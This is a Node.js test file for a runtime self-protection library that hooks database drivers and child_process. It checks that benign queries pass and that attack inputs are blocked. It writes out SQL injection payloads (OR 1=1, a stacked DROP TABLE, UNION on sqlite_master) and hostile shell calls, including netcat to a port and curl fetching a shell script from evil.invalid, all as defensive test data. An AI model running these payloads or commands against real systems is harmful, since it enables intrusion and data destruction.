'use strict';

const test = require('node:test');
const assert = require('node:assert/strict');
const childProcess = require('node:child_process');
const {
  installAutoRasp,
  uninstallAutoRasp,
  getAutoRaspState,
  wrapDbModule,
  checkSqlDirect,
} = require('../register');
const { AegisRaspError } = require('../src/dbHealth');

test('Zero-code Node preloader hooks pg, mysql2, better-sqlite3 & child_process with 0% FP on benign queries', () => {
  const captured = [];
  installAutoRasp({
    mode: 'block',
    astLearning: true,
    astLearningSamples: 4,
    onRaspEvent: (ev) => captured.push(ev),
  });

  try {
    const st = getAutoRaspState();
    assert.equal(st.installed, true);
    assert.equal(st.mode, 'block');
    assert.equal(st.astLearning, true);

    // 1. Mock `pg` module auto-wrapping
    class FakePgPool {
      query(sql, params) {
        return Promise.resolve({ rows: [{ ok: true, sql, params }] });
      }
    }
    class FakePgClient {
      query(sql, params) {
        return Promise.resolve({ rows: [{ ok: true, sql, params }] });
      }
    }
    const fakePg = wrapDbModule('pg', { Pool: FakePgPool, Client: FakePgClient });
    const pool = new fakePg.Pool();

    // Learn 4 benign parameterized SELECT shapes
    for (let i = 0; i < 4; i++) {
      pool.query('SELECT id, email FROM users WHERE id = $1', [i + 1]);
    }
    // Parameterized benign query with different value => 0% FP!
    pool.query('SELECT id, email FROM users WHERE id = $1', [999]);
    assert.equal(captured.length, 0);

    // Novel zero-day SQL AST drift (extra OR clause) => MUST throw AegisRaspError!
    assert.throws(
      () => pool.query("SELECT id, email FROM users WHERE id = 1 OR role = 'admin'"),
      (err) => err instanceof AegisRaspError && err.details.anomaly_type === 'sql_ast_drift'
    );

    // Stacked DDL query => MUST throw AegisRaspError!
    assert.throws(
      () => pool.query('SELECT * FROM users WHERE id = 1; DROP TABLE users'),
      (err) => err instanceof AegisRaspError && err.details.anomaly_type === 'stacked_query'
    );

    // 2. Mock `mysql2` auto-wrapping
    const fakeMysql = wrapDbModule('mysql2', {
      createPool: () => ({
        query: (sql) => ({ ok: true, sql }),
      }),
    });
    const mPool = fakeMysql.createPool();
    assert.equal(mPool.query('SELECT id, email FROM users WHERE id = ?').ok, true);
    assert.throws(
      () => mPool.query("SELECT * FROM users WHERE name = '' OR 1=1"),
      AegisRaspError
    );

    // 3. Mock `better-sqlite3` auto-wrapping
    class FakeSqlite {
      prepare(sql) {
        return { all: () => [{ sql }] };
      }
    }
    const WrappedSqlite = wrapDbModule('better-sqlite3', FakeSqlite);
    const sdb = new WrappedSqlite(':memory:');
    assert.equal(sdb.prepare('SELECT id, email FROM users WHERE id = ?').all().length, 1);
    assert.throws(
      () => sdb.prepare('SELECT * FROM users UNION SELECT null, sql FROM sqlite_master--'),
      AegisRaspError
    );

    // 4. `child_process` zero-code auto-hooking blocks interactive shells & netcat
    assert.throws(() => childProcess.spawn('bash', ['-c', 'id']), AegisRaspError);
    assert.throws(() => childProcess.execFile('nc', ['10.0.0.1', '4444']), AegisRaspError);
    assert.throws(() => childProcess.exec('curl http://evil.invalid/shell.sh'), AegisRaspError);

    assert.ok(captured.length >= 6);
    assert.ok(captured.every((e) => e.auto_rasp === true));

    // Direct benign check leaves zero extra errors
    assert.doesNotThrow(() => checkSqlDirect('SELECT id, email FROM users WHERE id = $1'));
  } finally {
    uninstallAutoRasp();
    assert.equal(getAutoRaspState().installed, false);
  }
});
